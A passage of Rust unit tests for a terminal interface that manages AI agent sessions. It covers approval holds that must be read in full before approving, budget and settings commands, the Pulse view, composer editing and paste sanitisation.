            assert!(text.starts_with("│ "), "row {i} escaped rail: {text:?}");
            assert!(row.width() <= body_w + 2, "row {i} exceeded card width: {}", row.width());
        }

        // Headings keep `#`, fences and `---` emit no synthetic box-drawing frame glyphs.
        let tricky = "# Fake Heading\n---\n```rust\nlet x = 1;\n```\n> quote";
        let styled = styled_body_lines(tricky, "", &[]);
        let joined: String = styled
            .iter()
            .map(|l| l.spans.iter().map(|s| s.content.as_ref()).collect::<String>())
            .collect::<Vec<_>>()
            .join("\n");
        assert!(joined.contains("# Fake Heading"), "heading must keep #: {joined}");
        for forbidden in ['╭', '╰', '─', '│'] {
            assert!(!joined.contains(forbidden), "agent text must not produce frame glyph {forbidden}: {joined}");
        }
    }

    /// U4: a mouse click on the Approve rectangle goes through `handle_mouse` -> `answer_hold`
    /// and answers the hold when read whole; clicking at the same coordinates before the hold is
    /// fully drawn does nothing.
    #[test]
    fn u4_click_on_approve_goes_through_handle_mouse_only_when_read_whole() {
        use kernel::holds::{Kind, Tier};

        let root = std::env::temp_dir().join(format!("ekip-u4-{}-{}", std::process::id(), kernel::kernel::wall_clock()));
        let folder = root.join("swarm");
        let state = root.join("state");
        std::fs::create_dir_all(&folder).unwrap();
        std::fs::create_dir_all(&state).unwrap();
        let k = Kernel::init_with(&folder, "ada", kernel::Setup { state: Some(state), ..kernel::Setup::default() }).unwrap();
        let ada = k.session_as("ada").unwrap();
        ada.create_space("main", kernel::Rule::Open, None).unwrap();
        let out = ada.create_space("out", kernel::Rule::Open, None).unwrap();
        ada.declare_outbox(&out, &kernel::Identity::generate().id(), &[Kind { name: "apply".into(), tier: Tier::Approval, inverse: true }]).unwrap();
        let bot = kernel::Identity::generate();
        ada.grant(&bot.id(), kernel::What::Write, Some(&out), false).unwrap();
        let long_body = (0..40).map(|i| format!("diff line {i}")).collect::<Vec<_>>().join("\n");
        k.session(bot).emit(&out, long_body.as_str(), &[], &["do:apply".into()], None, None).unwrap();
        k.step_holds(k.now()).unwrap();

        let me_key = k.store.load_key("ada").unwrap().id();
        let who = Who::of(&k, Some(&me_key)).unwrap();
        let snap = build_snapshot(&k, &ada, "u4", &who, 60_000).unwrap();
        assert_eq!(snap.holds.len(), 1);
        let hold_id = snap.holds[0].hold.clone();

        let mut app = App {
            active_space: "main".into(),
            main_feed: Vec::new(),
            space_feed: Vec::new(),
            input: String::new(),
            cursor_char: 0,
            composer_w: 0,
            history: Vec::new(),
            history_idx: None,
            scroll_up: 0,
            agents_scroll: 0,
            show_done: false,
            show_tree: false,
            hide_tools: true,
            panel: None,
            tab: CompactTab::Agents,
            tick: 0,
            status_flash: None,
            pending_settings: HashMap::new(),
            snap,
            hits: HitTargets::default(),
            pane: Some(Pane { hold: hold_id.clone(), top: 0, width: 0, rows: Vec::new(), drawn: Vec::new() }),
            read: HashSet::new(),
            focused: true,
            notify_mode: NotifyMode::Unfocused,
            unread_main: 0, pulse: Default::default(),
        };

        let mut terminal = Terminal::new(ratatui::backend::TestBackend::new(80, 20)).unwrap();
        terminal.draw(|f| draw(f, &mut app)).unwrap();
        // Hold is 40+ lines tall: not read whole yet, so Approve has no hit target.
        assert!(app.hits.hold_approve.is_none());
        let btn_y = app.hits.hold_reject.as_ref().expect("reject button present").0.y;
        let click = |col: u16, row: u16| MouseEvent {
            kind: MouseEventKind::Down(MouseButton::Left),
            column: col,
            row,
            modifiers: KeyModifiers::NONE,
        };
        // Clicking the disabled Approve spot before scrolling to the end does nothing.
        handle_mouse(&k, &ada, Some("ada"), Some(&me_key), &mut app, click(3, btn_y));
        assert!(app.pane.is_some(), "hold must remain open when unread");
        assert!(k.cards(k.now()).unwrap().iter().any(|c| c.hold == hold_id && c.state == HoldState::Waiting));

        // Scroll through the entire hold until it is marked read whole.
        for _ in 0..12 {
            app.scroll(-6);
            terminal.draw(|f| draw(f, &mut app)).unwrap();
        }
        let (approve_rect, target_id) = app.hits.hold_approve.clone().expect("approve button active once read whole");
        assert_eq!(target_id, hold_id);

        // Clicking inside the Approve rectangle routes through handle_mouse -> answer_hold -> kernel answer.
        handle_mouse(&k, &ada, Some("ada"), Some(&me_key), &mut app, click(approve_rect.x + 1, approve_rect.y));
        assert!(app.pane.is_none(), "approving hold should close pane");
        let card = k.cards(k.now()).unwrap().into_iter().find(|c| c.hold == hold_id).unwrap();
        assert_eq!(card.answered, Some(Say::Yes), "hold should record Say::Yes after clicking Approve");
        k.step_holds(k.now()).unwrap();
        let after = k.cards(k.now()).unwrap().into_iter().find(|c| c.hold == hold_id).unwrap();
        assert_ne!(after.state, HoldState::Waiting, "hold should advance out of Waiting on next step_holds");

        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn worktree_allocations_stay_out_of_chat_and_errors_keep_their_detail() {
        let note = |what: &str| NodeNote::for_chat(&kernel::node::Note::Worktree { agent: "reviewer".into(), what: what.into() });
        assert!(note("has a worktree of its own, on branch ekip/reviewer-3210, at /long/path").is_none());
        assert!(note("has its worktree again, on branch ekip/reviewer-3210, at /long/path").is_none());
        let release = "its worktree was removed, as its agent ended with nothing to wake it; branch ekip/reviewer-a0a8";
        assert!(note(&format!("{release} had nothing on it and was removed")).is_none());
        assert_eq!(note(&format!("{release} keeps its work")).unwrap().said, "reviewer kept branch ekip/reviewer-a0a8");
        assert!(note(&format!("{release} had nothing on it, and is kept: it could not be removed (locked)")).unwrap().alert);
        assert!(note("saved on branch ekip/saved").is_some());
        let close = |how| NodeNote::for_chat(&kernel::node::Note::Closed {
            agent: "reviewer".into(), wake: "abcd1234".into(), how, detail: "reason".into(),
        });
        assert!(close(How::Ended).is_none());
        for how in [How::Failed, How::Capped, How::Lost] {
            let warning = close(how).unwrap();
            assert!(warning.alert);
            assert_eq!(warning.quoted.as_deref(), Some("reason"));
        }
        let error = note("could not have its worktree removed, at /long/path").unwrap();
        assert!(error.alert && error.said.contains("/long/path"));
        assert_eq!(activity_count(1, "tool"), "1 tool");
        assert_eq!(activity_count(2, "turn"), "2 turns");
    }

    #[test]
    fn pulse_reads_only_listed_spaces_and_leaves_the_chat_as_it_was() {
        use kernel::agent::Give;
        use kernel::What;
        let root = std::env::temp_dir().join(format!("ekip-pulse-{}-{}", std::process::id(), kernel::kernel::wall_clock()));
        let folder = root.join("swarm");
        std::fs::create_dir_all(&folder).unwrap();
        let k = Kernel::init_with(&folder, "ada", kernel::Setup { state: Some(root.join("state")), ..kernel::Setup::default() }).unwrap();
        let ada = k.session_as("ada").unwrap();
        let main = ada.create_space("main", kernel::Rule::Open, None).unwrap();
        let work = ada.create_space("work", kernel::Rule::Open, None).unwrap();
        let rw: Vec<Give> = [&main, &work].iter().flat_map(|s| [Give::new(What::Read, Some(s), false), Give::new(What::Write, Some(s), false)]).collect();
        let a = ada.spawn_labelled(Some("alpha"), Some("alpha"), "seed", "claude", &rw, None).unwrap();
        let b = ada.spawn_labelled(Some("beta"), Some("beta"), "seed", "claude", &rw, None).unwrap();
        let alpha = k.session(k.store.load_agent_key("alpha").unwrap());
        let beta = k.session(k.store.load_agent_key("beta").unwrap());
        let journal = k.agents().unwrap().into_iter().find(|x| x.key == a.key).unwrap().id;
        alpha.emit(&main, "over to you", &[], &[kernel::lens::mention(&b.key)], None, None).unwrap();
        beta.emit(&work, "back to you", &[], &[kernel::lens::mention(&a.key)], None, None).unwrap();
        alpha.emit(&main, "a note to myself", &[], &[kernel::lens::mention(&a.key)], None, None).unwrap();
        // a journal is private to its agent: a mention there is never an edge
        alpha.emit(&journal, "thinking about beta", &[], &[kernel::lens::mention(&b.key)], None, None).unwrap();
        ada.emit(&main, "people are not agents", &[], &[kernel::lens::mention(&a.key)], None, None).unwrap();

        let who = Who::of(&k, Some(&ada.id())).unwrap();
        let mut app = bare_app("unsent draft");
        app.cursor_char = 3;
        app.scroll_up = 4;
        app.snap = build_snapshot(&k, &ada, "demo", &who, 1000).unwrap();
        assert!(app.snap.spaces.iter().all(|s| !s.name.starts_with("journal-")));
        let now = kernel::kernel::wall_clock();
        app.pulse.poll(&ada, &app.snap, now);
        assert_eq!(app.pulse.model.events().count(), 0, "closed Pulse must not read history");
        assert!(app.pulse.model.latest_sample().is_some());
        app.pulse.toggle();
        app.pulse.poll(&ada, &app.snap, now);
        let summary = app.pulse.model.summary().clone();
        assert_eq!((summary.agents, summary.edges, summary.two_way, summary.directed), (2, 1, 1, 2), "{summary:?}");
        assert_eq!(app.pulse.model.events().count(), 4, "the journal's event is not read");
        // read again: nothing is counted twice
        app.pulse.poll(&ada, &app.snap, now + 1);
        assert_eq!(app.pulse.model.summary().directed, 2);

        app.pulse.toggle();
        let press = |app: &mut App, code, mods| {
            let mut n = Notifier { protocol: NotifyProtocol::BellOnly, in_tmux: false, last: None };
            handle_key(&k, &ada, Some("ada"), Some(&ada.id()), &main, app, &mut n, "test", KeyEvent::new(code, mods)).unwrap()
        };
        let in_main = || ada.query(&Filter { spaces: vec![main.clone()], ..Filter::default() }, &kernel::Cursor::default(), 100).unwrap().0.len();
        let before = in_main();
        assert!(!press(&mut app, KeyCode::Char('l'), KeyModifiers::CONTROL));
        assert!(app.pulse.open);
        for code in [KeyCode::Char('x'), KeyCode::Char('2'), KeyCode::Backspace, KeyCode::Enter, KeyCode::Left, KeyCode::Up, KeyCode::Char('j'), KeyCode::Delete, KeyCode::Home] {
            assert!(!press(&mut app, code, KeyModifiers::NONE));
        }
        let click = |column, row, kind| MouseEvent { kind, column, row, modifiers: KeyModifiers::NONE };
        for kind in [MouseEventKind::ScrollUp, MouseEventKind::ScrollDown, MouseEventKind::Down(MouseButton::Left)] {
            handle_mouse(&k, &ada, Some("ada"), Some(&ada.id()), &mut app, click(5, 20, kind));
        }
        app.mark_main_unread();
        assert_eq!(app.unread_main, 1, "unread keeps counting while Pulse is open");
        assert_eq!(app.pulse.dest, pulse::Dest::Topology);
        assert!(!press(&mut app, KeyCode::Esc, KeyModifiers::NONE), "Esc closes the details first");
        assert!(app.pulse.open);
        assert!(!press(&mut app, KeyCode::Esc, KeyModifiers::NONE), "then returns to chat, and does not quit");
        assert!(!app.pulse.open);
        assert_eq!((app.input.as_str(), app.cursor_char, app.scroll_up, app.active_space.as_str()), ("unsent draft", 3, 4, "main"));
        assert_eq!(in_main(), before, "nothing was sent");
        assert!(!press(&mut app, KeyCode::Char('l'), KeyModifiers::CONTROL));
        assert!(app.pulse.open && app.pulse.dest == pulse::Dest::Topology, "Pulse reopens where it was");
        assert!(press(&mut app, KeyCode::Char('c'), KeyModifiers::CONTROL), "Ctrl+C still quits");

        // a space no longer listed takes what came from it out of every figure
        app.snap.spaces.retain(|s| s.name != "work");
        app.pulse.poll(&ada, &app.snap, now + 2);
        let summary = app.pulse.model.summary().clone();
        assert_eq!((summary.edges, summary.two_way, summary.directed), (1, 0, 1));
        // one the reader is refused is counted as such, and changes nothing else
        app.snap.spaces.push(SpaceRow { id: "not-an-id".into(), name: "odd".into(), badge: String::new(), count: 0 });
        app.pulse.poll(&ada, &app.snap, now + 3);
        assert_eq!(app.pulse.model.summary().directed, 1);

        // The node posts a session-end notice under the child’s own key.
        // A real reply with the same recipient must still count.
        let child = app.snap.threads.iter_mut().find(|t| t.key == a.key).unwrap();
        child.parent = Some(b.key.clone());
        let text = format!("{}finished", prompt::LAST_WORDS);
        alpha.emit(&main, text, &[], &[kernel::lens::mention(&b.key)], None, None).unwrap();
        app.pulse.poll(&ada, &app.snap, now + 4);
        assert_eq!(app.pulse.model.summary().directed, 1, "automatic fallback");
        alpha.emit(&main, "I finished", &[], &[kernel::lens::mention(&b.key)], None, None).unwrap();
        app.pulse.poll(&ada, &app.snap, now + 5);
        assert_eq!(app.pulse.model.summary().directed, 2, "deliberate reply");
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn brief_and_worktrees_leave_drafts_intact_and_mentions_stay_in_chat() {
        use kernel::agent::Give;
        use kernel::What;
        let root = std::env::temp_dir().join(format!("ekip-overview-{}-{}", std::process::id(), kernel::kernel::wall_clock()));
        let folder = root.join("swarm");
        std::fs::create_dir_all(&folder).unwrap();
        let k = Kernel::init_with(&folder, "ada", kernel::Setup { state: Some(root.join("state")), ..kernel::Setup::default() }).unwrap();
        let ada = k.session_as("ada").unwrap();
        let main = ada.create_space("main", kernel::Rule::Open, None).unwrap();
        let rw = [Give::new(What::Read, Some(&main), false), Give::new(What::Write, Some(&main), false)];
        let a = ada.spawn_labelled(Some("alpha"), Some("alpha"), "Check the budget", "claude", &rw, None).unwrap();
        let b = ada.spawn_labelled(Some("beta"), Some("beta"), "Check the budget", "claude", &rw, None).unwrap();
        let sender = k.session(k.store.load_agent_key("alpha").unwrap());
        sender.emit(&main, "unaddressed @beta", &[], &[], None, None).unwrap();
        sender.emit(&main, "Please verify", &[], &[kernel::lens::mention(&b.key)], None, None).unwrap();
        ada.emit(&main, "keep testing", &[], &[], None, None).unwrap();
        let rec = kernel::worktree::Record {
            repo: folder.clone(), branch: "ekip/alpha-1234".into(), base: Some("1234abcd".into()),
            path: Some(root.join("example-tree")), used: 0, kept: vec!["ekip/saved".into()], saved: None,
        };
        std::fs::write(k.store.state.join("worktrees.json"), serde_json::to_vec(&HashMap::from([(a.id, rec)])).unwrap()).unwrap();
        let mut app = bare_app("unsent draft");
        let who = Who::of(&k, Some(&ada.id())).unwrap();
        app.snap = build_snapshot(&k, &ada, "demo", &who, 1000).unwrap();
        let feed = load_space_feed(&k, &ada, &who, "main");
        assert!(feed.iter().find(|i| i.body == "unaddressed @beta").unwrap().recipients.is_empty());
        let item = feed.iter().find(|i| i.body == "Please verify").unwrap();
        assert_eq!(item.recipients, vec![who.name(&b.key)]);
        let press = |app: &mut App, code, mods| {
            let mut n = Notifier { protocol: NotifyProtocol::BellOnly, in_tmux: false, last: None };
            handle_key(&k, &ada, Some("ada"), Some(&ada.id()), &main, app, &mut n, "test", KeyEvent::new(code, mods)).unwrap()
        };
        let render = |app: &mut App| {
            let mut term = Terminal::new(ratatui::backend::TestBackend::new(100, 26)).unwrap();
            term.draw(|f| draw(f, app)).unwrap();
            term.backend().buffer().content().iter().map(|c| c.symbol()).collect::<String>()
        };
        assert!(!press(&mut app, KeyCode::Char('b'), KeyModifiers::CONTROL));
        let brief = render(&mut app);
        assert_eq!(brief.matches("Check the budget").count(), 1, "{brief}");
        assert!(brief.contains("alpha") && brief.contains("beta") && brief.contains("keep testing"));
        assert!(!brief.contains("Please verify"));
        press(&mut app, KeyCode::Char('w'), KeyModifiers::CONTROL);
        let trees = render(&mut app);
        assert!(trees.contains("ekip/alpha-1234") && trees.contains("example-tree") && trees.contains("ekip/saved"), "{trees}");
        press(&mut app, KeyCode::Enter, KeyModifiers::NONE);
        press(&mut app, KeyCode::Esc, KeyModifiers::NONE);
        assert!(app.panel.is_none() && app.input == "unsent draft" && app.main_feed.is_empty());
        let peer = Who::of(&k, Some(&a.key)).unwrap();
        app.main_feed = feed;
        for item in &mut app.main_feed { item.mentions.clear(); }
        let flow = render(&mut app);
        assert!(flow.contains(&format!("╰→ @{}  Please verify", who.name(&b.key))), "{flow}");
        assert!(!flow.contains("· @beta") && flow.matches("@beta").count() == 2);
        let mut panel = details::Panel::new(details::View::Brief);
        panel.poll(&sender, &peer);
        app.panel = Some(panel);
        let limited = render(&mut app);
        assert!(!limited.contains("Check the budget") && !limited.contains("keep testing"));
        assert!(limited.contains("Please verify"));
        let _ = std::fs::remove_dir_all(root);
    }

    #[test]
    fn open_context_and_closed_charges_are_separate_and_tool_names_can_be_hidden() {
        let mut app = bare_app("");
        app.snap.budget_basis = Basis::Uncached;
        app.snap.tokens_budget = Some(5_000_000);
        let mut live: LiveSession = serde_json::from_value(serde_json::json!({
            "wake":"w", "agent":"a", "key":"abcdef01", "body":"sample", "opened_at":1, "turns":3, "tool_calls":2,
            "last_tool":"cargo test", "budget_estimate":211000
        })).unwrap();
        assert_eq!(phase_label(Some(&live)), "Running");
        assert_eq!(context_label(&live.progress), "Context unknown");
        live.progress = body::Progress { phase: Some(body::Phase::Writing), context_used: Some(50000), context_window: Some(200000) };
        app.snap.live.push(live);
        app.snap.live_names.push("tester abcdef01".into());
        app.snap.threads.push(ThreadRow {
            key: "abcdef01".into(), parent: None, label: "tester abcdef01".into(), body: "sample".into(), model: None,
            effort: None, role: None, state: AgentState::Running, elapsed_s: 12, tool_calls: 2, last_tool: Some("cargo test".into()),
            sessions: 1, tokens: 0, estimated: 0, unreported: 0, live_estimate: 211000, last_failed: None, waits: vec![],
        });
        let mut term = Terminal::new(ratatui::backend::TestBackend::new(188, 45)).unwrap();
        for hide in [false, true] {
            app.hide_tools = hide;
            term.draw(|f| draw(f, &mut app)).unwrap();
            let screen: String = term.backend().buffer().content().iter().map(|c| c.symbol()).collect();
            assert!(screen.contains("5M uncached tokens") && !screen.contains("211k") && !screen.contains("0+~"), "{screen}");
            assert!(screen.contains("Writing") && screen.contains("25% context"), "{screen}");
            for internal in ["Sealed agents", "Open agents", "OVERVIEW", "RECENT MENTIONS", "BODIES", "1 wake", "3 turns", "2 tools"] {
                assert!(!screen.contains(internal), "unexpected {internal}: {screen}");
            }
            assert!(screen.contains("MODELS") && !screen.contains("HOLDS"));
            assert_eq!(screen.contains("cargo test"), !hide);
        }
    }

    #[test]
    fn channel_composer_top_shortcuts_and_lower_left_budget() {
        let mut app = bare_app("");
        app.snap.budget_basis = Basis::Uncached;
        app.snap.tokens_budget = Some(5_000_000);
        app.snap.tokens_used = 1_900_000;
        for w in [188, 124, 120, 106, 100, 86, 80] {
            let mut term = Terminal::new(ratatui::backend::TestBackend::new(w, 26)).unwrap();
            term.draw(|f| draw(f, &mut app)).unwrap();
            let rows: Vec<String> = term.backend().buffer().content().chunks(w as usize)
                .map(|r| r.iter().map(|c| c.symbol()).collect()).collect();
            let top = rows[..2].join(" ");
            for hint in ["Brief", "Worktrees", "Tools", "/budget", "/config", "Quit", "Pulse"] {
                assert!(top.contains(hint), "{w}: {top}");
            }
            assert!(rows[23].contains("Message #main") && !rows[23].contains("/config"));
            if w >= 120 {
                assert!(!top.contains("uncached"));
                assert!(rows[22].starts_with("│DAILY BUDGET") && rows[22].contains("38% used"));
                assert!(rows[24].starts_with("│5M uncached tokens"));
                let bar = term.backend().buffer();
                assert_eq!(bar[(1, 23)].symbol(), "█");
                assert_eq!(bar[(1, 23)].fg, Color::Cyan);
                assert_eq!(bar[(20, 23)].bg, Color::DarkGray);
            } else {
                assert!(top.contains("38% used"), "{top}");
            }
        }
    }

    #[test]
    fn compact_budget_uses_closed_usage_and_warns_before_exhaustion() {
        let mut snap = bare_app("").snap;
        snap.budget_basis = Basis::Uncached;
        snap.tokens_budget = Some(5_000_000);
        for (used, suffix, color) in [
            (0, "", Color::Gray), (1, " · <1% used", Color::Gray),
            (1_900_000, " · 38% used", Color::Gray), (4_999_999, " · 99% used", Color::Yellow),
        ] {
            snap.tokens_used = used;
            assert_eq!(budget_summary(&snap), (format!("Daily budget  5M uncached tokens{suffix}"), color));
        }
        snap.tokens_used = 5_000_000;
        assert_eq!(budget_summary(&snap).1, Color::LightRed);
        snap.tokens_budget = Some(0);
        assert_eq!(budget_summary(&snap).0, "Budget paused");
    }

    pub(super) fn bare_app(input: &str) -> App {
        App {
            active_space: "main".into(),
            main_feed: Vec::new(),
            space_feed: Vec::new(),
            input: input.to_string(),
            cursor_char: input.chars().count(),
            composer_w: 0,
            history: Vec::new(),
            history_idx: None,
            scroll_up: 0,
            agents_scroll: 0,
            show_done: false,
            show_tree: false,
            hide_tools: true,
            panel: None,
            tab: CompactTab::Agents,
            tick: 0,
            status_flash: None,
            pending_settings: HashMap::new(),
            snap: Snapshot { trees: HashMap::new(), folder_name: "swarm".into(), live: Vec::new(), live_names: Vec::new(), threads: Vec::new(), holds: Vec::new(), spaces: Vec::new(), bodies: Vec::new(), budget_basis: Default::default(), tokens_used: 0, tokens_budget: None, pulse_sessions: Vec::new(), last_ctx: HashMap::new(), schedules: Vec::new(), schedules_at_ms: 0, },
            hits: HitTargets::default(),
            pane: None,
            read: HashSet::new(),
            focused: true,
            notify_mode: NotifyMode::Unfocused,
            unread_main: 0,
            pulse: Default::default(),
        }
    }

    #[test]
    fn settings_enter_edits_the_budget_and_submits_only_valid_model_defaults() {
        use kernel::holds::{Kind, Tier};
        let root = std::env::temp_dir().join(format!("ekip-settings-{}-{}", std::process::id(), kernel::kernel::wall_clock()));
        let folder = root.join("swarm");
        std::fs::create_dir_all(&folder).unwrap();
        let k = Kernel::init_with(&folder, "ada", kernel::Setup { state: Some(root.join("state")), ..kernel::Setup::default() }).unwrap();
        let ada = k.session_as("ada").unwrap();
        let main = ada.create_space("main", kernel::Rule::Open, None).unwrap();
        let space = ada.create_space("config", kernel::Rule::Open, None).unwrap();
        let key = kernel::Identity::generate();
        k.store.save_key("adapter-config", &key).unwrap();
        ada.declare_outbox(&space, &key.id(), &[Kind { name: "configure".into(), tier: Tier::Free, inverse: true }]).unwrap();
        let spec = body::Spec { acp: vec![std::env::current_exe().unwrap().display().to_string()], model: Some("before".into()), ..Default::default() };
        body::set_bodies(&k.store, &std::collections::BTreeMap::from([("worker".to_string(), spec)])).unwrap();
        let enter = |line: &str, person: Option<&str>| {
            let mut app = bare_app(line);
            let key = KeyEvent::new(KeyCode::Enter, KeyModifiers::NONE);
            handle_key(&k, &ada, person, Some(&ada.id()), &main, &mut app, &mut Notifier::detect(), "test", key).unwrap();
            app
        };
        let read = enter("/config", None);
        let board = ada.create_space("work", kernel::Rule::Open, None).unwrap();
        let overrides = || ada.recovery_strategy(&board, &ada.id()).unwrap().human;
        enter("Pause recovery", None);
        assert_eq!(overrides(), Default::default());
        let changed = enter("For recovery, prefer Worker and use two workers and wait 30 seconds between attempts.", Some("ada"));
        assert!(changed.main_feed.iter().any(|i| i.body.contains("worker target 2")));
        assert_eq!(overrides().prefer.unwrap(), ["worker"]);
        assert_eq!(overrides().cooldown_ms, Some(30_000));
        enter("Please pause recovery in #work.", Some("ada"));
        assert_eq!(overrides().paused, Some(true));
        enter("Resume recovery", Some("ada"));
        assert_eq!(overrides().paused, None);
        assert_eq!(overrides().target_parallelism, Some(2));
        enter("Clear recovery overrides", Some("ada"));
        assert_eq!(overrides(), Default::default());
        enter("/recovery work pause", None);
        enter("/recovery work attempts 0", Some("ada"));
        enter("/recovery work pause\n/recovery work clear", Some("ada"));
        assert_eq!(overrides(), Default::default());
        enter("/recovery work prefer claude codex", Some("ada"));
        enter("/recovery work pause", Some("ada"));
        assert_eq!(overrides().paused, Some(true));
        enter("/recovery work resume", Some("ada"));
        assert_eq!(overrides().paused, None);
        assert_eq!(overrides().prefer.unwrap(), ["claude", "codex"]);
        let read_back = enter("/recovery work", Some("ada"));
        assert!(read_back.main_feed.iter().any(|i| i.body.contains("Recovery overrides for work") && i.body.contains("codex")));
        enter("/recovery work clear", Some("ada"));
        assert_eq!(overrides(), Default::default());
        assert!(read.main_feed.iter().any(|i| i.body.contains("worker · model before")));
        assert!(read.main_feed.iter().any(|i| i.body.contains("/model <name> <model>")));
        let worker = ada.spawn(Some("runner"), "test", "worker", &[], None).unwrap();
        let runner_key = k.store.load_agent_key("runner").unwrap();
        let wake = k.open_wake(&worker, &runner_key, &[kernel::wake::Trigger::Spawn], false, &kernel::lens::Caps::default()).unwrap().wake;
        let live = LiveSession {
            progress: Default::default(),
            budget_estimate: Some(112_905),
            budget_basis: Default::default(),
            wake: wake.clone(),
            agent: worker.id,
            key: worker.key,
            label: Some("runner".into()),
            body: "worker".into(),
            opened_at: k.now(),
            turns: 1,
            tool_calls: 0,
            last_tool: None,
            model: None,
        };
        std::fs::write(k.store.state.join("live.json"), serde_json::to_vec(&[live]).unwrap()).unwrap();
        let with_live = enter("/budget", None);
        assert!(with_live.main_feed.iter().any(|i| i.body.contains("~112905 open estimate")));
        k.close_wake(&wake, How::Ended, &std::collections::BTreeMap::from([("reported_tokens".into(), 50)])).unwrap();
        let closed = enter("/budget", None);
        assert!(closed.main_feed.iter().any(|i| i.body.contains("50 reported") && !i.body.contains("open estimate")));
        enter("/budget 10M", None);
        enter("/budget 0", Some("ada"));
        enter("/budget 1M\n/effort worker high", Some("ada"));
        enter("/budget 9999999999999999999999M", Some("ada"));
        assert_eq!(k.budget().unwrap(), None);
        enter("/budget 12M/day", Some("ada"));
        assert_eq!(k.budget().unwrap(), Some(12_000_000));
        for bad in ["/model unknown anything", "/effort worker typo", "/model worker too many", "/config typo"] {
            assert!(enter(bad, Some("ada")).pending_settings.is_empty());
        }
        let mut app = enter("/model worker after", Some("ada"));
        let effort = enter("/effort worker high", Some("ada"));
        assert_eq!(effort.pending_settings.len(), 1);
        assert_eq!(app.pending_settings.len(), 1);
        k.step_holds(k.now()).unwrap();
        let mut cards = k.cards(k.now()).unwrap();
        assert_eq!(cards.len(), 2);
        settings::check(&mut app, &cards);
        assert!(!app.pending_settings.is_empty(), "a queued request is not a saved setting");
        let card = cards.iter_mut().find(|c| app.pending_settings.contains_key(&c.act)).unwrap();
        let op: serde_json::Value = serde_json::from_str(card.text.as_ref().unwrap()).unwrap();
        assert_eq!(op, serde_json::json!({"op":"set_body", "body":"worker", "model":"after"}));
        card.state = HoldState::Done;
        settings::check(&mut app, &cards);
        assert!(app.pending_settings.is_empty());
        assert!(app.main_feed.last().unwrap().body.contains("Saved for future sessions"));
        let filter = Filter { spaces: vec![main], ..Default::default() };
        assert!(ada.query(&filter, &kernel::Cursor::default(), 30).unwrap().0.is_empty(), "settings commands never become chat");
        std::fs::remove_dir_all(root).unwrap();
    }

    fn row(start: usize, end: usize, hard: bool) -> ComposerRow {
        ComposerRow { start, end, hard }
    }

    /// The composer wraps at its width, a line break starts a row, and the cursor is drawn at
    /// its true row and column, in terminal columns.
    #[test]
    fn composer_wraps_and_places_the_cursor() {
        // ASCII: rows of five; at the wrap edge the cursor starts the next row
        let t = "hello world";
        let rows = composer_rows(t, 5);
        assert_eq!(rows, vec![row(0, 5, false), row(5, 10, false), row(10, 11, true)]);
        assert_eq!(composer_cursor(t, &rows, 0), (0, 0));
        assert_eq!(composer_cursor(t, &rows, 4), (0, 4));
        assert_eq!(composer_cursor(t, &rows, 5), (1, 0));
        assert_eq!(composer_cursor(t, &rows, 11), (2, 1));

        // wide characters take two columns, and one never straddles the edge
        let t = "日本語x";
        let rows = composer_rows(t, 5);
        assert_eq!(rows, vec![row(0, 2, false), row(2, 4, true)]);
        assert_eq!(composer_cursor(t, &rows, 1), (0, 2));
        assert_eq!(composer_cursor(t, &rows, 3), (1, 2));
        assert_eq!(composer_cursor(t, &rows, 4), (1, 3));

        // line breaks: each closes its row, and the cursor after a trailing one is on a new row
        let t = "ab\ncd\n";
        let rows = composer_rows(t, 10);
        assert_eq!(rows, vec![row(0, 2, true), row(3, 5, true), row(6, 6, true)]);
        assert_eq!(composer_cursor(t, &rows, 2), (0, 2));
        assert_eq!(composer_cursor(t, &rows, 3), (1, 0));
        assert_eq!(composer_cursor(t, &rows, 6), (2, 0));

        // no width yet: nothing wraps; an empty input is one empty row
        assert_eq!(composer_rows(&"x".repeat(300), 0).len(), 1);
        assert_eq!(composer_rows("", 10), vec![row(0, 0, true)]);
    }

    /// A paste is one edit at the cursor: line breaks kept and made `\n`, a tab made spaces,
    /// other control characters dropped, and nothing sent.
    #[test]
    fn a_paste_goes_in_at_the_cursor_with_its_line_breaks() {
        assert_eq!(clean_paste("a\r\nb\rc\nd\te\u{7}f\u{1b}[31m"), "a\nb\nc\nd    ef[31m");
        let mut app = bare_app("startend");
        app.cursor_char = 5;
        app.paste("line one\r\nline two\r\n");
        assert_eq!(app.input, "startline one\nline two\nend");
        assert_eq!(app.cursor_char, 5 + "line one\nline two\n".chars().count());
        assert!(app.history.is_empty() && app.main_feed.is_empty(), "a paste never sends");
        // and the text stays editable around the cursor
        app.backspace();
        app.insert_char(' ');
        assert_eq!(app.input, "startline one\nline two end");
    }

    /// Up and Down move between rows keeping the column, and say when there is no row that way
    /// (the history then takes the key); Home and End act on the line the cursor is on.
    #[test]
    fn up_down_home_end_move_within_the_lines() {
        let mut app = bare_app("one\ntwo long\nx");
        // the cursor is at the end: row 2, column 1
        assert!(!app.move_row(1), "no row below the last");
        assert!(app.move_row(-1));
        assert_eq!(app.cursor_char, 5, "row 1, column 1: after the t of two");
        assert!(app.move_row(-1));
        assert_eq!(app.cursor_char, 1);
        assert!(!app.move_row(-1), "no row above the first: the history's turn");
        // a column past a short row's end lands at that end
        app.cursor_char = 12; // `two long|`
        assert!(app.move_row(-1));
        assert_eq!(app.cursor_char, 3);
        assert!(app.move_row(1));
        assert_eq!(app.cursor_char, 7, "the column is kept from the row it came from");

        app.cursor_char = 6;
        app.line_home();
        assert_eq!(app.cursor_char, 4);
        app.line_end();
        assert_eq!(app.cursor_char, 12);
        app.cursor_char = 13;
        app.line_home();
        assert_eq!(app.cursor_char, 13);

        // a single line: no rows to move between, Up and Down stay the history's
        let mut one = bare_app("just one line");
        assert!(!one.move_row(-1) && !one.move_row(1));

        // a wrapped row: moving down never lands on the edge drawn as the next row's start
        let mut wrapped = bare_app("abcdefghij");
        wrapped.composer_w = 4;
        wrapped.cursor_char = 3;
        assert!(wrapped.move_row(1));
        assert_eq!(wrapped.cursor_char, 7);
        assert_eq!(composer_cursor(&wrapped.input, &composer_rows(&wrapped.input, 4), 7), (1, 3));
    }

    /// The feed's time: `HH:MM` the same day, with the date on an earlier day and the year in
    /// an earlier year, each in local time by its own offset.
    #[test]
    fn a_feed_time_is_local_and_dated_on_an_earlier_day() {
        let now = 1_796_738_520_000; // 2026-12-08 14:02 UTC
        assert_eq!(stamp_text(now, 0, now, 0), "14:02");
        assert_eq!(stamp_text(now, 3600, now, 3600), "15:02");
